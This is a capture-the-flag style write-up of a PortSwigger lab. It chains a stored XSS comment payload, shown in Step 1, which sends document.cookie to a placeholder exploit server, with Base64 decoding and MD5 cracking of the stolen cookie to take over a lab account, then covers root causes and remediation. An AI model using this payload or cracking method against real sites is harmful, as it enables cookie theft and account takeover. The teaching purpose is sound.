# Lab: Offline password cracking

## 🎯 Lab Information

| Category | Value |
|----------|-------|
| Platform | PortSwigger Web Security Academy |
| Topic | Authentication Vulnerabilities |
| Lab | Offline password cracking |
| Difficulty | Apprentice |
| Status | ✅ Solved |

---

# 📖 Lab Objective

This lab contains a vulnerable **Stay logged in** feature that stores sensitive authentication information inside a cookie.

The objective is to steal another user's remember-me cookie using a Stored Cross-Site Scripting (Stored XSS) vulnerability, recover the user's password through offline password cracking, and log in as the victim.

---

# 🧠 Concept

This lab demonstrates how several vulnerabilities can be chained together to achieve full account compromise.

```
Stored XSS
      │
      ▼
Steal Remember-Me Cookie
      │
      ▼
Decode Cookie
      │
      ▼
Recover Password Hash
      │
      ▼
Offline Password Cracking
      │
      ▼
Login as Victim
```

Unlike online brute-force attacks, offline password cracking occurs entirely on the attacker's machine, making it invisible to the target application.

---

# 🔍 Enumeration

Before exploiting the application, identify the available attack surface.

Observations:

- Users are allowed to submit comments on blog posts.
- Submitted comments are stored permanently.
- Other users automatically view stored comments.
- An Exploit Server is provided.
- The application uses a **Stay logged in** cookie for persistent authentication.

These observations indicate that Stored XSS can be used to steal another user's authentication cookie.

---

# ⚔️ Exploitation

## Step 1 — Inject a Stored XSS Payload

Navigate to a blog post and submit the following payload in the **Comment** field.

```html
<script>
document.location='https://YOUR-EXPLOIT-SERVER/exploit?'+document.cookie
</script>
```

### Why?

The application stores comments without properly sanitizing user input.

When another user visits the page, the JavaScript executes in their browser and redirects them to the attacker's Exploit Server while appending their cookies to the URL.

---

## Step 2 — Capture the Victim's Cookie

Open the Exploit Server logs and wait until the victim loads the malicious comment.

A request similar to the following will appear:

```
GET /exploit?stay-logged-in=<cookie>
```

Copy the value of the **stay-logged-in** cookie.

### Why?

The victim's browser automatically executed the injected JavaScript.

Because the authentication cookie is accessible through `document.cookie`, it is transmitted to the attacker's server.

---

## Step 3 — Decode the Cookie

Open **Burp Suite → Decoder**.

Paste the cookie value and select **Smart Decode**.

The decoded result becomes:

```
carlos:26323c16d5f4dabff3bb136f2460a943
```

The cookie contains:

```
Username : carlos
Hash     : 26323c16d5f4dabff3bb136f2460a943
```

### Why?

The application stores the cookie using the following format:

```
Base64(username:md5(password))
```

Base64 is only an encoding mechanism, not encryption.

Anyone who obtains the cookie can easily recover its contents.

---

## Step 4 — Crack the Password Hash

Copy only the MD5 hash.

```
26323c16d5f4dabff3bb136f2460a943
```

Paste the hash into CrackStation.

The recovered password is:

```
onceuponatime
```

### Why?

The application stores passwords using an unsalted MD5 hash.

Since MD5 is extremely fast and widely precomputed in rainbow tables, commonly used passwords can often be recovered almost instantly.

---

## Step 5 — Login as Carlos

Return to the lab.

Login using the recovered credentials.

```
Username: carlos
Password: onceuponatime
```

After successful authentication, the lab is solved.

### Why?

The attacker successfully recovered the victim's real password through offline password cracking.

Unlike online password guessing, no interaction with the login page was required during the cracking process, making the attack difficult for the application to detect.

---

# 🔬 Root Cause

The account compromise is possible because multiple security weaknesses exist simultaneously.

## Stored XSS

The application stores user-supplied HTML without proper output encoding, allowing arbitrary JavaScript execution.

---

## Sensitive Cookies Accessible via JavaScript

The **Stay logged in** cookie does not use the **HttpOnly** attribute.

As a result, JavaScript can read the cookie using:

```javascript
document.cookie
```

---

## Insecure Remember-Me Implementation

Instead of storing a random authentication token, the application stores:

```
Base64(username:md5(password))
```

If an attacker steals this cookie, they immediately obtain the user's password hash.

---

## Weak Password Hashing

Passwords are stored using unsalted MD5.

MD5 is considered cryptographically broken for password storage because it is extremely fast and vulnerable to rainbow table attacks.

---

# 🛡️ Remediation

Several improvements should be implemented to prevent this attack chain.

## Prevent Stored XSS

- Validate all user input.
- Encode HTML output before rendering.
- Implement a strong Content Security Policy (CSP).

---

## Protect Authentication Cookies

Authentication cookies should always include:

- HttpOnly
- Secure
- SameSite

This prevents JavaScript from accessing sensitive cookies.

---

## Use Secure Remember-Me Tokens

Never store usernames or password hashes inside cookies.

Instead, generate a long random token that references a server-side session.

Example:

```
Random Token
        │
        ▼
Server Database
        │
        ▼
Authenticated User
```

---

## Use Modern Password Hashing

Replace MD5 with password hashing algorithms specifically designed for password storage.

Recommended algorithms:

- Argon2id
- bcrypt
- scrypt

Each password should also use a unique random salt.

---

# 🎓 Key Takeaways

This lab demonstrates how several individually moderate vulnerabilities can be chained together into a critical account takeover.

Attack chain:

```
Stored XSS
      ↓
Cookie Theft
      ↓
Cookie Decoding
      ↓
Password Hash Recovery
      ↓
Offline Password Cracking
      ↓
Account Takeover
```

The most important lesson is that authentication cookies should never expose reusable credential information, and password hashes should always use modern salted hashing algorithms.

---

# 🏷️ Skills Practiced

- Stored Cross-Site Scripting (Stored XSS)
- Cookie Theft
- Exploit Server
- Burp Suite Decoder
- Base64 Decoding
- MD5 Hash Identification
- Offline Password Cracking
- Authentication Testing
- Account Takeover
- Secure Session Management
